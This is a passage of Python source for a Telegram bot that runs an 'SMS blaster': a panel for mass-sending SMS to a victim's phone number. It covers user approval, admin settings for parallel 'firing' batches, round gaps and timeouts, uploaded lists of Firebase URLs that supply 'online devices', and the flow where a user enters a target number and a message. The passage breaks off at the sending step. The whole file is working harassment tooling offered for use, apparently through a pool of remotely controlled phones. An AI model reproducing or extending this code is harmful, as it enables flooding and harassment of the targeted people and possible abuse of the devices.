    return (f"⚡ 𝘼𝘿𝙑𝘼𝙉𝘾𝙀𝘿 𝙎𝙈𝙎 𝘽𝙇𝘼𝙎𝙏𝙀𝙍\n\n"
            f"👋 𝙒𝙀𝙇𝘾𝙊𝙈𝙀 ✨\n"
            f"🚀 𝙐𝙇𝙏𝙄𝙈𝘼𝙏𝙀 𝙏𝙀𝙎𝙏𝙀𝙍\n\n"
            f"🟢 𝘖𝘯𝘭𝘪𝘯𝘦 𝘋𝘦𝘷𝘪𝘤𝘦𝘴: {get_online_device_count()}\n\n"
            f"𝙋𝙍𝙀𝙎𝙎 𝘽𝙊𝙈𝘽 𝙏𝙊 𝙎𝙏𝘼𝙍𝙏 👇")


def cancel_keyboard():
    return {"inline_keyboard": [[{"text": "❌ CANCEL", "callback_data": "cancel_flow", "style": "danger"}]]}


def start_keyboard():
    return {"inline_keyboard": [
        [{"text": "🚀 START FIRING", "callback_data": "bomb_confirm_start", "style": "success"}],
        [{"text": "❌ CANCEL", "callback_data": "cancel_flow", "style": "danger"}]
    ]}


def stop_keyboard():
    return {"inline_keyboard": [[{"text": "🛑 STOP", "callback_data": "stop_sending", "style": "danger"}]]}


def pending_keyboard():
    return {"inline_keyboard": [[{"text": "🔄 Check Status", "callback_data": "check_status", "style": "primary"}]]}


def approval_keyboard(uid):
    return {"inline_keyboard": [[
        {"text": "✅ APPROVE", "callback_data": f"appr_ok_{uid}", "style": "success"},
        {"text": "❌ REJECT", "callback_data": f"appr_no_{uid}", "style": "danger"}
    ]]}


def approved_list_keyboard():
    users = load_users()
    approved = [(uid, u) for uid, u in users.items() if u.get("status") == "approved" and not is_admin(uid)]
    if not approved:
        return None
    return {"inline_keyboard": [[{"text": f"❌ {uid}", "callback_data": f"appr_rm_{uid}", "style": "danger"}] for uid, _ in approved]}


def firing_config_text():
    pb = get_parallel_batch()
    rg = get_round_gap()
    ft = get_fire_timeout()
    pb_display = "ALL online" if pb <= 0 else str(pb)
    return (f"⚙️ 𝙁𝙄𝙍𝙄𝙉𝙂 𝘾𝙊𝙉𝙁𝙄𝙂\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"⚡ 𝙋𝙖𝙧𝙖𝙡𝙡𝙚𝙡 𝘽𝙖𝙩𝙘𝙝 : {pb_display}\n"
            f"⏱ 𝙍𝙤𝙪𝙣𝙙 𝙂𝙖𝙥 : {rg}s\n"
            f"🕒 𝙁𝙞𝙧𝙚 𝙏𝙞𝙢𝙚𝙤𝙪𝙩 : {ft}s\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"𝙏𝙖𝙥 𝙩𝙤 𝙘𝙝𝙖𝙣𝙜𝙚 👇")


def firing_config_keyboard():
    return {"inline_keyboard": [
        [{"text": "⚡ Parallel Batch", "callback_data": "cfg_parallel", "style": "primary"}],
        [{"text": "⏱ Round Gap (sec)", "callback_data": "cfg_gap", "style": "primary"}],
        [{"text": "🕒 Fire Timeout (sec)", "callback_data": "cfg_timeout", "style": "primary"}],
        [{"text": "🔙 Back", "callback_data": "cfg_back", "style": "success"}]
    ]}


def admin_panel_keyboard():
    bot_is_on = get_bot_status()
    bot_btn_text = "🟢 BOT: ON" if bot_is_on else "🔴 BOT: OFF"
    return {"inline_keyboard": [
        [{"text": bot_btn_text, "callback_data": "toggle_bot", "style": "success" if bot_is_on else "danger"}],
        [{"text": "👥 View Users", "callback_data": "admin_users", "style": "primary"},
         {"text": "📊 Stats", "callback_data": "admin_stats", "style": "primary"}],
        [{"text": "✅ Approved Users", "callback_data": "admin_approved", "style": "success"}],
        [{"text": "⚙️ Firing Config", "callback_data": "cfg_panel", "style": "primary"}],
        [{"text": "🔥 Firebase Config", "callback_data": "admin_firebase", "style": "primary"}],
        [{"text": "🧪 Test Firebase", "callback_data": "fb_test", "style": "success"}],
        [{"text": "🛡 Protect List", "callback_data": "admin_protect", "style": "primary"}],
        [{"text": "👤 User Mode", "callback_data": "switch_user", "style": "success"}]
    ]}


def notify_admin_approval(chat_id, sender):
    username = sender.get("username", "")
    fname = sender.get("first_name", "")
    note = (f"🔔 𝙉𝙀𝙒 𝙐𝙎𝙀𝙍 𝙍𝙀𝙌𝙐𝙀𝙎𝙏\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🆔 𝙄𝘿 : {chat_id}\n"
            f"👤 𝙉𝙖𝙢𝙚 : {fname}\n"
            f"📛 𝙐𝙨𝙚𝙧 : @{username}\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"𝙏𝙖𝙥 𝙩𝙤 𝙖𝙥𝙥𝙧𝙤𝙫𝙚 𝙤𝙧 𝙧𝙚𝙟𝙚𝙘𝙩 👇")
    admin_id = admin_chat_id()
    if not admin_id:
        log("❌ ADMIN_CHAT_ID not configured — cannot send approval request")
        return False
    result = send(admin_id, note, reply_markup=approval_keyboard(chat_id))
    if result and result.get("ok"):
        log(f"✅ Approval request sent to admin for {chat_id}")
        return True
    log(f"❌ Failed to notify admin: {result}")
    return False


def send_pending_message(chat_id):
    send(chat_id,
         "⏳ 𝘼𝘾𝘾𝙀𝙎𝙎 𝙋𝙀𝙉𝘿𝙄𝙉𝙂\n"
         "━━━━━━━━━━━━━━━━━━━━━━\n\n"
         "🕒 𝙔𝙤𝙪𝙧 𝙧𝙚𝙦𝙪𝙚𝙨𝙩 𝙞𝙨 𝙬𝙖𝙞𝙩𝙞𝙣𝙜\n"
         "𝙛𝙤𝙧 𝙖𝙙𝙢𝙞𝙣 𝙖𝙥𝙥𝙧𝙤𝙫𝙖𝙡\n\n"
         "✅ 𝙔𝙤𝙪 𝙬𝙞𝙡𝙡 𝙗𝙚 𝙣𝙤𝙩𝙞𝙛𝙞𝙚𝙙 𝙤𝙣𝙘𝙚 𝙖𝙥𝙥𝙧𝙤𝙫𝙚𝙙",
         reply_markup=pending_keyboard())


# ========== HANDLER ==========
def handle_update(update):
    try:
        return _handle_update_inner(update)
    except Exception as exc:
        log(f"handle_update error: {exc}\n{traceback.format_exc()}")
        return {"status": "error"}


def _handle_update_inner(update):
    if not update:
        return {"status": "error"}
    callback = update.get("callback_query")
    message = update.get("message") or (callback.get("message") if callback else None)
    if not message:
        return {"status": "error"}
    chat_id = str(message.get("chat", {}).get("id", ""))
    text = (message.get("text", "") if not callback else callback.get("data", "")).strip()
    if not chat_id:
        return {"status": "error"}

    sender = message.get("from", {}) or {}

    document = message.get("document") if not callback else None
    is_txt_upload = False
    if document:
        file_name = document.get("file_name", "").lower()
        mime_type = document.get("mime_type", "")
        if file_name.endswith(".txt") or mime_type == "text/plain":
            is_txt_upload = True

    if not callback and message.get("message_id") and not is_txt_upload:
        delete_message(chat_id, message.get("message_id"))

    sessions = load_sessions()
    if chat_id in sessions:
        sessions[chat_id]["last_seen"] = time.time()
        save_sessions(sessions)

    users = load_users()

    # ===== ADMIN APPROVAL CALLBACKS =====
    if callback and text.startswith("appr_"):
        if not is_admin(chat_id):
            telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "❌ Admin only"})
            return {"status": "success"}
        parts = text.split("_")
        action = parts[1]
        target_uid = parts[2] if len(parts) > 2 else ""
        msg_id = message.get("message_id")

        if action == "ok":
            users[target_uid] = users.get(target_uid, {})
            users[target_uid]["status"] = "approved"
            users[target_uid]["approved_by"] = admin_chat_id()
            users[target_uid]["approved_at"] = int(time.time())
            save_users(users)
            pending = get_pending_users()
            if target_uid in pending:
                del pending[target_uid]
                save_pending(pending)
            send(target_uid, "✅ 𝘼𝙋𝙋𝙍𝙊𝙑𝙀𝘿!\n\n🎉 𝙔𝙤𝙪 𝙝𝙖𝙫𝙚 𝙗𝙚𝙚𝙣 𝙖𝙥𝙥𝙧𝙤𝙫𝙚𝙙\n\n👉 𝙐𝙨𝙚 /start 𝙩𝙤 𝙗𝙚𝙜𝙞𝙣")
            edit_message(chat_id, msg_id, f"✅ 𝘼𝙋𝙋𝙍𝙊𝙑𝙀𝘿\n🆔 {target_uid}")
            telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "✅ Approved"})
            _flush_cache(force=True)
            return {"status": "success"}

        if action == "no":
            users[target_uid] = users.get(target_uid, {})
            users[target_uid]["status"] = "rejected"
            save_users(users)
            pending = get_pending_users()
            if target_uid in pending:
                del pending[target_uid]
                save_pending(pending)
            send(target_uid, "❌ 𝙍𝙀𝙅𝙀𝘾𝙏𝙀𝘿\n\n🚫 𝙔𝙤𝙪𝙧 𝙖𝙘𝙘𝙚𝙨𝙨 𝙧𝙚𝙦𝙪𝙚𝙨𝙩 𝙬𝙖𝙨 𝙧𝙚𝙟𝙚𝙘𝙩𝙚𝙙\n\n👉 𝙐𝙨𝙚 /start 𝙩𝙤 𝙧𝙚𝙦𝙪𝙚𝙨𝙩 𝙖𝙜𝙖𝙞𝙣")
            edit_message(chat_id, msg_id, f"❌ 𝙍𝙀𝙅𝙀𝘾𝙏𝙀𝘿\n🆔 {target_uid}")
            telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "❌ Rejected"})
            _flush_cache(force=True)
            return {"status": "success"}

        if action == "rm":
            users[target_uid] = users.get(target_uid, {})
            users[target_uid]["status"] = "removed"
            users[target_uid]["removed_at"] = int(time.time())
            save_users(users)
            send(target_uid, "🚫 𝘼𝘾𝘾𝙀𝙎𝙎 𝙍𝙀𝙈𝙊𝙑𝙀𝘿\n\n⚠️ 𝘼𝙘𝙘𝙚𝙨𝙨 𝙝𝙖𝙨 𝙗𝙚𝙚𝙣 𝙧𝙚𝙢𝙤𝙫𝙚𝙙\n\n👉 𝙐𝙨𝙚 /start 𝙩𝙤 𝙧𝙚𝙦𝙪𝙚𝙨𝙩 𝙖𝙜𝙖𝙞𝙣")
            edit_message(chat_id, msg_id, f"✅ 𝙍𝙀𝙈𝙊𝙑𝙀𝘿\n🆔 {target_uid}")
            telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "✅ Removed"})
            _flush_cache(force=True)
            return {"status": "success"}

    # ===== CHECK STATUS =====
    if callback and text == "check_status":
        cur = users.get(chat_id, {}).get("status", "pending")
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"),
                                                  "text": "⏳ Still pending" if cur == "pending" else ("✅ Approved" if cur == "approved" else "❌ Not approved")})
        if cur == "pending":
            return {"status": "success"}
        if cur == "approved":
            send(chat_id, main_menu_text(), reply_markup=main_menu_keyboard())
            return {"status": "success"}
        send_pending_message(chat_id)
        return {"status": "success"}

    # ===== START OVER =====
    if callback and text == "start_over":
        cur = users.get(chat_id, {}).get("status", "pending")
        if not is_admin(chat_id) and cur == "pending":
            telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "⏳ Pending"})
            send_pending_message(chat_id)
            return {"status": "success"}
        if not is_admin(chat_id) and cur != "approved":
            telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "❌ Not approved"})
            return {"status": "success"}
        sessions[chat_id] = {**sessions.get(chat_id, {}), "state": "idle", "last_seen": time.time()}
        save_sessions(sessions)
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "🔄 Starting"})
        send(chat_id, main_menu_text(), reply_markup=main_menu_keyboard())
        return {"status": "success"}

    # ===== REMOVED/REJECTED → reset to pending =====
    if not is_admin(chat_id) and chat_id in users:
        cur = users[chat_id].get("status", "pending")
        if cur in ("removed", "rejected"):
            users[chat_id]["status"] = "pending"
            users[chat_id]["registered_at"] = int(time.time())
            save_users(users)
            pending = get_pending_users()
            pending[chat_id] = {"at": int(time.time()), "username": sender.get("username", ""), "first_name": sender.get("first_name", "")}
            save_pending(pending)
            send_pending_message(chat_id)
            notify_admin_approval(chat_id, sender)
            _flush_cache(force=True)
            return {"status": "success"}

    # ===== NEW USER =====
    if chat_id not in users and not is_admin(chat_id):
        users[chat_id] = {
            "username": sender.get("username", ""),
            "first_name": sender.get("first_name", ""),
            "status": "pending",
            "registered_at": int(time.time())
        }
        save_users(users)
        pending = get_pending_users()
        pending[chat_id] = {"at": int(time.time()), "username": sender.get("username", ""), "first_name": sender.get("first_name", "")}
        save_pending(pending)
        send_pending_message(chat_id)
        notify_admin_approval(chat_id, sender)
        _flush_cache(force=True)
        return {"status": "success"}

    # ===== PENDING GATE =====
    user_status = users.get(chat_id, {}).get("status", "pending")
    if not is_admin(chat_id) and user_status != "approved":
        send_pending_message(chat_id)
        if user_status == "pending":
            notify_admin_approval(chat_id, sender)
        return {"status": "success"}

    session = sessions.get(chat_id, {})
    state = session.get("state", "idle")
    admin = is_admin(chat_id) and session.get("role", "admin") == "admin"

    # ===== ADMIN COMMANDS =====
    if is_admin(chat_id) and text in ("/admin", "/user"):
        session["role"] = "user" if text == "/user" else "admin"
        session["state"] = "idle"
        session["last_seen"] = time.time()
        sessions[chat_id] = session
        save_sessions(sessions)
        if text == "/user":
            replace_ui(chat_id, "👤 User Mode\n\nReady to send SMS?", reply_markup=main_menu_keyboard())
        else:
            replace_ui(chat_id, "🔐 CONTROL CENTER\n📊 System stats\n\n" + get_admin_stats(), reply_markup=admin_panel_keyboard())
        _flush_cache(force=True)
        return {"status": "success"}

    # ===== TXT UPLOAD HANDLER (Admin only) =====
    if admin and is_txt_upload:
        file_id = document.get("file_id")
        file_name = document.get("file_name", "uploaded.txt")
        if not file_id:
            replace_ui(chat_id, "❌ 𝙉𝙤 𝙛𝙞𝙡𝙚 𝙄𝘿", reply_markup=admin_panel_keyboard())
            return {"status": "success"}

        replace_ui(chat_id, "⏳ 𝙍𝙚𝙖𝙙𝙞𝙣𝙜 𝙏𝙓𝙏 𝙛𝙞𝙡𝙚...", reply_markup=admin_panel_keyboard())

        content = telegram_get_file(file_id, timeout=60)
        if content is None:
            replace_ui(chat_id, "❌ 𝙁𝙖𝙞𝙡𝙚𝙙 𝙩𝙤 𝙙𝙤𝙬𝙣𝙡𝙤𝙖𝙙 𝙛𝙞𝙡𝙚", reply_markup=admin_panel_keyboard())
            return {"status": "success"}

        try:
            text_content = content.decode("utf-8", "replace")
        except Exception:
            replace_ui(chat_id, "❌ 𝙀𝙣𝙘𝙤𝙙𝙞𝙣𝙜 𝙚𝙧𝙧𝙤𝙧", reply_markup=admin_panel_keyboard())
            return {"status": "success"}

        raw_lines = re.split(r'[\n\r,]+', text_content)
        new_urls = []
        for line in raw_lines:
            line = line.strip()
            if not line:
                continue
            if re.match(r'^https?://', line):
                new_urls.append(line.rstrip("/"))

        if not new_urls:
            replace_ui(chat_id,
                       f"❌ 𝙉𝙤 𝙫𝙖𝙡𝙞𝙙 𝙁𝙞𝙧𝙚𝙗𝙖𝙨𝙚 𝙐𝙍𝙇𝙨 𝙛𝙤𝙪𝙣𝙙\n\n"
                       f"📄 𝙁𝙞𝙡𝙚 : {file_name}\n"
                       f"📊 𝙇𝙞𝙣𝙚𝙨 𝙧𝙚𝙖𝙙 : {len(raw_lines)}\n\n"
                       f"𝙀𝙭𝙥𝙚𝙘𝙩𝙚𝙙: 𝙝𝙩𝙩𝙥://... 𝙥𝙚𝙧 𝙡𝙞𝙣𝙚",
                       reply_markup=admin_panel_keyboard())
            return {"status": "success"}

        settings = load_settings()
        existing = settings.get("firebase_urls", [])
        combined = list(existing)
        added_count = 0
        for url in new_urls:
            if url not in combined:
                combined.append(url)
                added_count += 1

        settings["firebase_urls"] = combined
        save_settings(settings)
        _flush_cache(force=True)

        with REFRESH_LOCK:
            DEVICES_CACHE["devices"] = []
            LAST_REFRESH_TIME["time"] = 0

        replace_ui(chat_id,
                   f"✅ 𝙁𝙄𝙍𝙀𝘽𝘼𝙎𝙀 𝙇𝙊𝘼𝘿𝙀𝘿\n"
                   f"━━━━━━━━━━━━━━━━━━━━━━\n"
                   f"📄 𝙁𝙞𝙡𝙚 : {file_name}\n"
                   f"📊 𝙐𝙍𝙇𝙨 𝙞𝙣 𝙛𝙞𝙡𝙚 : {len(new_urls)}\n"
                   f"✅ 𝙉𝙚𝙬 𝙖𝙙𝙙𝙚𝙙 : {added_count}\n"
                   f"🔁 𝘿𝙪𝙥𝙡𝙞𝙘𝙖𝙩𝙚𝙨 : {len(new_urls) - added_count}\n"
                   f"📦 𝙏𝙤𝙩𝙖𝙡 𝙞𝙣 𝙥𝙖𝙣𝙚𝙡 : {len(combined)}\n"
                   f"━━━━━━━━━━━━━━━━━━━━━━\n"
                   f"🔄 𝘿𝙚𝙫𝙞𝙘𝙚 𝙘𝙖𝙘𝙝𝙚 𝙧𝙚𝙛𝙧𝙚𝙨𝙝𝙞𝙣𝙜...",
                   reply_markup=admin_panel_keyboard())

        threading.Thread(target=lambda: get_all_devices_fresh(), daemon=True).start()
        return {"status": "success"}

    if admin and callback and text == "cfg_back":
        sessions[chat_id]["state"] = "idle"
        save_sessions(sessions)
        replace_ui(chat_id, "🔐 CONTROL CENTER\n\n" + get_admin_stats(), reply_markup=admin_panel_keyboard())
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "🔙 Back"})
        return {"status": "success"}

    if admin and callback and text == "admin_stats":
        replace_ui(chat_id, get_admin_stats(), reply_markup=admin_panel_keyboard())
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "✅"})
        return {"status": "success"}

    if admin and callback and text == "admin_approved":
        users = load_users()
        approved = [(uid, u) for uid, u in users.items() if u.get("status") == "approved" and not is_admin(uid)]
        if not approved:
            replace_ui(chat_id, "✅ 𝘼𝙋𝙋𝙍𝙊𝙑𝙀𝘿 𝙐𝙎𝙀𝙍𝙎\n\n❌ No approved users", reply_markup=admin_panel_keyboard())
            telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "Empty"})
            return {"status": "success"}
        lines = [f"✅ 𝘼𝙋𝙋𝙍𝙊𝙑𝙀𝘿 𝙐𝙎𝙀𝙍𝙎 ({len(approved)})\n━━━━━━━━━━━━━━━━━━━━━━"]
        for i, (uid, u) in enumerate(approved, 1):
            lines.append(f"{i}. 🆔 {uid}  @{u.get('username') or '-'}")
        lines.append("\n𝙏𝙖𝙥 𝙖 𝙪𝙨𝙚𝙧 𝙩𝙤 𝙧𝙚𝙢𝙤𝙫𝙚 👇")
        replace_ui(chat_id, "\n".join(lines), reply_markup=approved_list_keyboard())
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "List"})
        return {"status": "success"}

    if admin and callback and text == "toggle_bot":
        new_status = toggle_bot_status()
        replace_ui(chat_id, "🔐 CONTROL CENTER\n\n" + get_admin_stats(), reply_markup=admin_panel_keyboard())
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"),
                                                  "text": "✅ ON" if new_status else "🔴 OFF"})
        return {"status": "success"}

    if admin and callback and text == "switch_user":
        sessions[chat_id]["role"] = "user"
        save_sessions(sessions)
        replace_ui(chat_id, "👤 User Mode", reply_markup=main_menu_keyboard())
        _flush_cache(force=True)
        return {"status": "success"}

    if admin and callback and text == "cfg_panel":
        replace_ui(chat_id, firing_config_text(), reply_markup=firing_config_keyboard())
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "⚙️ Config"})
        return {"status": "success"}

    if admin and callback and text == "cfg_parallel":
        sessions[chat_id] = {**sessions.get(chat_id, {}), "state": "cfg_parallel_input", "role": "admin", "last_seen": time.time()}
        save_sessions(sessions)
        cur = get_parallel_batch()
        cur_display = "ALL online" if cur <= 0 else str(cur)
        replace_ui(chat_id,
                   f"⚡ 𝙋𝘼𝙍𝘼𝙇𝙇𝙀𝙇 𝘽𝘼𝙏𝘾𝙃\n━━━━━━━━━━━━━━━━━━━━━━\n"
                   f"📊 𝘾𝙪𝙧𝙧𝙚𝙣𝙩 : {cur_display}\n\n"
                   f"𝙎𝙚𝙣𝙙 𝙖 𝙣𝙪𝙢𝙗𝙚𝙧 (0 = 𝘼𝙇𝙇)",
                   reply_markup=cancel_keyboard())
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "⚡ Parallel"})
        return {"status": "success"}

    if admin and callback and text == "cfg_gap":
        sessions[chat_id] = {**sessions.get(chat_id, {}), "state": "cfg_gap_input", "role": "admin", "last_seen": time.time()}
        save_sessions(sessions)
        replace_ui(chat_id,
                   f"⏱ 𝙍𝙊𝙐𝙉𝘿 𝙂𝘼𝙋\n━━━━━━━━━━━━━━━━━━━━━━\n"
                   f"📊 𝘾𝙪𝙧𝙧𝙚𝙣𝙩 : {get_round_gap()}s\n\n"
                   f"𝙎𝙚𝙣𝙙 𝙨𝙚𝙘𝙤𝙣𝙙𝙨",
                   reply_markup=cancel_keyboard())
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "⏱ Gap"})
        return {"status": "success"}

    if admin and callback and text == "cfg_timeout":
        sessions[chat_id] = {**sessions.get(chat_id, {}), "state": "cfg_timeout_input", "role": "admin", "last_seen": time.time()}
        save_sessions(sessions)
        replace_ui(chat_id,
                   f"🕒 𝙁𝙄𝙍𝙀 𝙏𝙄𝙈𝙀𝙊𝙐𝙏\n━━━━━━━━━━━━━━━━━━━━━━\n"
                   f"📊 𝘾𝙪𝙧𝙧𝙚𝙣𝙩 : {get_fire_timeout()}s\n\n"
                   f"𝙎𝙚𝙣𝙙 𝙨𝙚𝙘𝙤𝙣𝙙𝙨",
                   reply_markup=cancel_keyboard())
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "🕒 Timeout"})
        return {"status": "success"}

    if admin and state == "cfg_parallel_input" and text and not text.startswith("/"):
        try:
            v = max(0, int(re.sub(r"\D", "", text)))
        except (ValueError, TypeError):
            replace_ui(chat_id, "❌ 𝙄𝙣𝙫𝙖𝙡𝙞𝙙", reply_markup=cancel_keyboard())
            return {"status": "success"}
        settings = load_settings()
        settings["parallel_batch"] = v
        save_settings(settings)
        sessions[chat_id]["state"] = "idle"
        save_sessions(sessions)
        _flush_cache(force=True)
        replace_ui(chat_id, firing_config_text(), reply_markup=firing_config_keyboard())
        return {"status": "success"}

    if admin and state == "cfg_gap_input" and text and not text.startswith("/"):
        try:
            v = max(0, int(re.sub(r"\D", "", text)))
        except (ValueError, TypeError):
            replace_ui(chat_id, "❌ 𝙄𝙣𝙫𝙖𝙡𝙞𝙙", reply_markup=cancel_keyboard())
            return {"status": "success"}
        settings = load_settings()
        settings["round_gap"] = v
        save_settings(settings)
        sessions[chat_id]["state"] = "idle"
        save_sessions(sessions)
        _flush_cache(force=True)
        replace_ui(chat_id, firing_config_text(), reply_markup=firing_config_keyboard())
        return {"status": "success"}

    if admin and state == "cfg_timeout_input" and text and not text.startswith("/"):
        try:
            v = max(5, int(re.sub(r"\D", "", text)))
        except (ValueError, TypeError):
            replace_ui(chat_id, "❌ 𝙄𝙣𝙫𝙖𝙡𝙞𝙙", reply_markup=cancel_keyboard())
            return {"status": "success"}
        settings = load_settings()
        settings["fire_timeout"] = v
        save_settings(settings)
        sessions[chat_id]["state"] = "idle"
        save_sessions(sessions)
        _flush_cache(force=True)
        replace_ui(chat_id, firing_config_text(), reply_markup=firing_config_keyboard())
        return {"status": "success"}

    if admin and callback and text == "admin_protect":
        protected = get_protected_list()
        if not protected:
            replace_ui(chat_id, "🛡 𝙋𝙍𝙊𝙏𝙀𝘾𝙏 𝙇𝙄𝙎𝙏\n\n❌ No numbers protected", reply_markup=admin_panel_keyboard())
            telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "Empty"})
            return {"status": "success"}
        lines = [f"🛡 𝙋𝙍𝙊𝙏𝙀𝘾𝙏𝙀𝘿 ({len(protected)})\n━━━━━━━━━━━━━━━━━━━━━━"]
        for i, (num, info) in enumerate(protected.items(), 1):
            lines.append(f"{i}. 📞 {num}  (by {info.get('protected_by', '?')})")
        btns = [[{"text": f"❌ {num}", "callback_data": f"admin_prot_rm_{num}", "style": "danger"}] for num in protected.keys()]
        btns.append([{"text": "🔙 Back", "callback_data": "cfg_back", "style": "success"}])
        replace_ui(chat_id, "\n".join(lines), reply_markup={"inline_keyboard": btns})
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "List"})
        return {"status": "success"}

    if admin and callback and text.startswith("admin_prot_rm_"):
        number = text.replace("admin_prot_rm_", "")
        remove_protected_number(number)
        protected = get_protected_list()
        lines = [f"🛡 𝙋𝙍𝙊𝙏𝙀𝘾𝙏𝙀𝘿 ({len(protected)})\n━━━━━━━━━━━━━━━━━━━━━━"]
        for i, (num, info) in enumerate(protected.items(), 1):
            lines.append(f"{i}. 📞 {num}  (by {info.get('protected_by', '?')})")
        btns = [[{"text": f"❌ {num}", "callback_data": f"admin_prot_rm_{num}", "style": "danger"}] for num in protected.keys()]
        btns.append([{"text": "🔙 Back", "callback_data": "cfg_back", "style": "success"}])
        replace_ui(chat_id, "\n".join(lines), reply_markup={"inline_keyboard": btns})
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "✅ Removed"})
        return {"status": "success"}

    if text == "/start":
        if not get_bot_status() and not is_admin(chat_id):
            replace_ui(chat_id, "🛑 𝘉𝘖𝘛 𝘐𝘚 𝘖𝘍𝘍")
            return {"status": "success"}
        replace_ui(chat_id, main_menu_text(), reply_markup=main_menu_keyboard())
        return {"status": "success"}

    if callback and text == "cancel_flow":
        sessions[chat_id] = {**sessions.get(chat_id, {}), "state": "idle", "last_seen": time.time()}
        save_sessions(sessions)
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "❌ Cancelled"})
        replace_ui(chat_id, main_menu_text(), reply_markup=main_menu_keyboard())
        _flush_cache(force=True)
        return {"status": "success"}

    if callback and text == "protect_start":
        used = count_protected_by_user(int(chat_id)) if chat_id.isdigit() else 0
        if used >= 2:
            telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "❌ LIMIT"})
            replace_ui(chat_id, "🛡 𝙇𝙄𝙈𝙄𝙏 𝙍𝙀𝘼𝘾𝙃𝙀𝘿\n\n📊 Max 2 numbers", reply_markup=main_menu_keyboard())
            return {"status": "success"}
        sessions[chat_id] = {**sessions.get(chat_id, {}), "state": "protect_number", "last_seen": time.time()}
        save_sessions(sessions)
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "🛡 Protect"})
        replace_ui(chat_id,
                   f"🛡 𝙋𝙍𝙊𝙏𝙀𝘾𝙏 𝙉𝙐𝙈𝘽𝙀𝙍\n━━━━━━━━━━━━━━━━━━━━━━\n\n"
                   f"📞 𝙎𝙀𝙉𝘿 10-𝘿𝙄𝙂𝙄𝙏 𝙉𝙐𝙈𝘽𝙀𝙍\n(𝙬𝙞𝙩𝙝𝙤𝙪𝙩 91)\n\n"
                   f"📊 𝙐𝙨𝙚𝙙: {used}/2",
                   reply_markup=cancel_keyboard())
        return {"status": "success"}

    if state == "protect_number" and text and not text.startswith("/"):
        number = re.sub(r"\D", "", text)
        if len(number) != 10:
            replace_ui(chat_id, "❌ 𝙄𝙉𝙑𝘼𝙇𝙄𝘿\n\n10-𝙙𝙞𝙜𝙞𝙩 𝙬𝙞𝙩𝙝𝙤𝙪𝙩 91", reply_markup=cancel_keyboard())
            return {"status": "success"}
        uid = int(chat_id) if chat_id.isdigit() else 0
        used = count_protected_by_user(uid)
        if used >= 2:
            sessions[chat_id]["state"] = "idle"
            save_sessions(sessions)
            replace_ui(chat_id, "🛡 𝙇𝙄𝙈𝙄𝙏 𝙍𝙀𝘼𝘾𝙃𝙀𝘿", reply_markup=main_menu_keyboard())
            return {"status": "success"}
        already, _ = is_number_protected(number)
        if already:
            sessions[chat_id]["state"] = "idle"
            save_sessions(sessions)
            replace_ui(chat_id, f"⚠️ 𝘼𝙇𝙍𝙀𝘼𝘿𝙔 𝙋𝙍𝙊𝙏𝙀𝘾𝙏𝙀𝘿\n📞 {number}", reply_markup=main_menu_keyboard())
            return {"status": "success"}
        protect_number(number, uid)
        sessions[chat_id]["state"] = "idle"
        save_sessions(sessions)
        replace_ui(chat_id, f"🛡 𝙋𝙍𝙊𝙏𝙀𝘾𝙏𝙀𝘿 ✅\n📞 {number}\n📊 𝙐𝙨𝙚𝙙: {used + 1}/2", reply_markup=main_menu_keyboard())
        return {"status": "success"}

    if callback and text == "bomb_start":
        sessions[chat_id] = {**sessions.get(chat_id, {}), "state": "bomb_number", "last_seen": time.time()}
        save_sessions(sessions)
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "💣 BOMB"})
        replace_ui(chat_id, "⚡ 𝘽𝙇𝘼𝙎𝙏𝙀𝙍\n\n📞 𝙎𝙀𝙉𝘿 𝙉𝙐𝙈𝘽𝙀𝙍", reply_markup=cancel_keyboard())
        return {"status": "success"}

    if state == "bomb_number" and text and not text.startswith("/"):
        mobile = re.sub(r"\D", "", text)
        if len(mobile) < 10:
            replace_ui(chat_id, "❌ 𝘐𝘕𝘝𝘈𝘓𝘐𝘋", reply_markup=cancel_keyboard())
            return {"status": "success"}
        protected, _ = is_number_protected(mobile)
        if protected:
            sessions[chat_id]["state"] = "idle"
            save_sessions(sessions)
            replace_ui(chat_id, f"🛡 𝙋𝙍𝙊𝙏𝙀𝘾𝙏𝙀𝘿\n📞 {mobile}", reply_markup=main_menu_keyboard())
            return {"status": "success"}
        sessions[chat_id] = {**sessions.get(chat_id, {}), "state": "bomb_message", "target": mobile, "last_seen": time.time()}
        save_sessions(sessions)
        replace_ui(chat_id, f"⚡ 𝘽𝙇𝘼𝙎𝙏𝙀𝙍\n\n✅ 𝙏𝘼𝙍𝙂𝙀𝙏 : {mobile}\n\n✍️ 𝙏𝙔𝙋𝙀 𝙈𝙀𝙎𝙎𝘼𝙂𝙀", reply_markup=cancel_keyboard())
        return {"status": "success"}

    if state == "bomb_message" and text and not text.startswith("/"):
        target = session.get("target")
